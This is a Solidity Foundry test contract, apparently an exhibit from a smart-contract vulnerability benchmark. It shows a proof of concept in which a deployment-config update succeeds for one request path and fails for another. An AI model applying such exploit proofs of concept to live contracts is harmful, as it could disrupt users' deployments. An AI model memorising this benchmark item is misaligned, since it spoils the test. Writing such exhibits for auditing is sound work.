// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_293_L15_r1 is ExhibitHarness {
    address private constant CREATOR = address(0xB0B);
    address private constant WORKER = address(0x1234);

    bytes32 private constant PID_CONTROL = keccak256("control-project");
    bytes32 private constant PID_DIRECT = keccak256("direct-project");

    function _updateData(bytes32 pid, bytes32 requestID) private pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken),
            pid,
            requestID,
            "updated-config"
        );
    }

    function _createControlRequest() private returns (bytes32 requestID) {
        vm.prank(CREATOR);
        requestID = blueprint.createAgentWithToken(
            PID_CONTROL, "proposal", address(0), "server", address(mockToken)
        );
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(PID_CONTROL, requestID);
    }

    function _createDirectRequest() private returns (bytes32 requestID) {
        vm.prank(CREATOR);
        requestID = blueprint.createProjectIDAndDeploymentRequest(PID_DIRECT, "proposal", "server");
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(PID_DIRECT, requestID);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        blueprint.addPaymentAddress(address(mockToken));

        bytes32 controlReq = _createControlRequest();
        vm.prank(CREATOR);
        bool okBefore = _probe(
            "updateWorkerDeploymentConfig",
            address(blueprint),
            _updateData(PID_CONTROL, controlReq)
        );
        assertTrue(okBefore, "control update failed");

        bytes32 directReq = _createDirectRequest();
        vm.prank(CREATOR);
        bool okAfter = _probe(
            "updateWorkerDeploymentConfig",
            address(blueprint),
            _updateData(PID_DIRECT, directReq)
        );
        assertFalse(okAfter, "direct request update succeeded");
    }
}
